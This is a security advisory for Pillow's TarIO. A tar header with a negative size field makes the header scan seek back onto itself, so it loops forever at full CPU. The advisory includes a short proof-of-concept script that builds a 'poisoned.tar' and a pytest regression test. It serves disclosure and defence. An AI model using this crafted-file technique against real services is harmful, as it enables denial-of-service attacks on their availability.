---
id: "ghsa-3j72-p6qg-6xp7"
title: "GHSA-3j72-p6qg-6xp7: Pillow: TarIO negative size field causes infinite CPU-spin loop"
aliases:
  - "GHSA-3j72-p6qg-6xp7"
  - "CVE-2026-96642"
order: 79738977
ghsa:
  id: "GHSA-3j72-p6qg-6xp7"
  severity: "HIGH"
  published: "2026-10-22T16:01:46Z"
  modified: "2026-10-22T16:01:47Z"
  ecosystems:
    - "PyPI"
  packages:
    - "Pillow"
  cwes:
    - "CWE-835"
---

# GHSA-3j72-p6qg-6xp7: Pillow: TarIO negative size field causes infinite CPU-spin loop

| Field | Value |
| --- | --- |
| Advisory | GHSA-3j72-p6qg-6xp7 |
| Aliases | CVE-2026-96642 |
| GitHub severity | HIGH |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:P/VC:N/VI:N/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-835](https://cwe.mitre.org/data/definitions/835.html) |
| Published | 2026-10-22T16:01:46Z |
| Modified | 2026-10-22T16:01:47Z |
| Reviewed by GitHub | 2026-10-22T16:01:46Z |
| Published by NVD | 2026-10-21T21:20:32Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| PyPI | Pillow | introduced 0, fixed 13.0.0 |  |

## Details

##### Summary
`TarIO.__init__` does not check that a tar header's size field is positive. A crafted header with a negative size makes it seek backward onto itself. This causes an infinite loop that uses 100% CPU and never returns.

##### Details
`TarIO.__init__` reads 512-byte tar headers one at a time, looking for a member with a given name. For each header it reads the size field and skips ahead to the next header:

```python
size = int(s[124:135], 8)
...
self.fh.seek((size + 511) & (~511), io.SEEK_CUR)
```
There is no check that size is zero or more. A tar header can set this field to a negative octal value. For size = -512, the seek offset comes out to exactly -512, which cancels the 512 bytes the loop had just read. The file position goes right back to where this loop step started.

The loop only stops on end of file or when a header name starts with a null byte. Neither happens, since the same header keeps showing up again. The loop never ends on its own.

##### Steps to reproduce

This uses Tests/images/hopper.tar, a normal file already in the Pillow test suite. It only changes the size field of the first header.

```python
from PIL import TarIO

with open("Tests/images/hopper.tar", "rb") as f:
    data = bytearray(f.read())

# Set the size field (bytes 124 to 135) to a negative octal value.
# Octal 1000 is 512, so this is size = -512.
data[124:135] = b"  -00001000"

with open("poisoned.tar", "wb") as f:
    f.write(data)

# "does-not-exist" does not match the header name, so TarIO must
# keep scanning. This call never returns.
TarIO.TarIO("poisoned.tar", "does-not-exist")
```

We confirmed this with ps. The process sits at 98 to 100% CPU and never exits on its own. It only stops if killed from outside.

A pytest version of this, using pytest-timeout so the test does not hang forever, is below. On the current code it fails with Failed: Timeout (>3.0s) from pytest-timeout.

```python
from __future__ import annotations

from pathlib import Path

import pytest

from PIL import TarIO

SOURCE_TAR = "Tests/images/hopper.tar"


@pytest.mark.timeout(3)
def test_negative_size_field_does_not_hang(tmp_path: Path) -> None:
    with open(SOURCE_TAR, "rb") as f:
        data = bytearray(f.read())

    data[124:135] = b"  -00001000"  # octal 1000 = decimal 512, negated

    poisoned_tar = tmp_path / "poisoned.tar"
    poisoned_tar.write_bytes(data)

    with pytest.raises((OSError, ValueError)):
        with TarIO.TarIO(str(poisoned_tar), "does-not-exist"):
            pass
```
##### Impact

- Availability: an attacker who can get a crafted tar file passed to TarIO.TarIO() can hang the process at full CPU with a file just over 512 bytes.
- Confidentiality: none.
- Integrity: none.
- TarIO is a small helper class. It is not used by Image.open() and is not on the default path most Pillow users hit. An app has to call PIL.TarIO.TarIO(path, member_name) directly for this to matter, which some apps do to read an image out of a tar archive.

## References

- WEB: <https://github.com/python-pillow/Pillow/security/advisories/GHSA-3j72-p6qg-6xp7>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-96642>
- WEB: <https://github.com/python-pillow/Pillow/pull/10012>
- WEB: <https://github.com/python-pillow/Pillow/commit/19b695fdcc5eddc37374e2b1645fc4185edaf71d>
- PACKAGE: <https://github.com/python-pillow/Pillow>
- WEB: <https://github.com/python-pillow/Pillow/releases/tag/13.0.0>
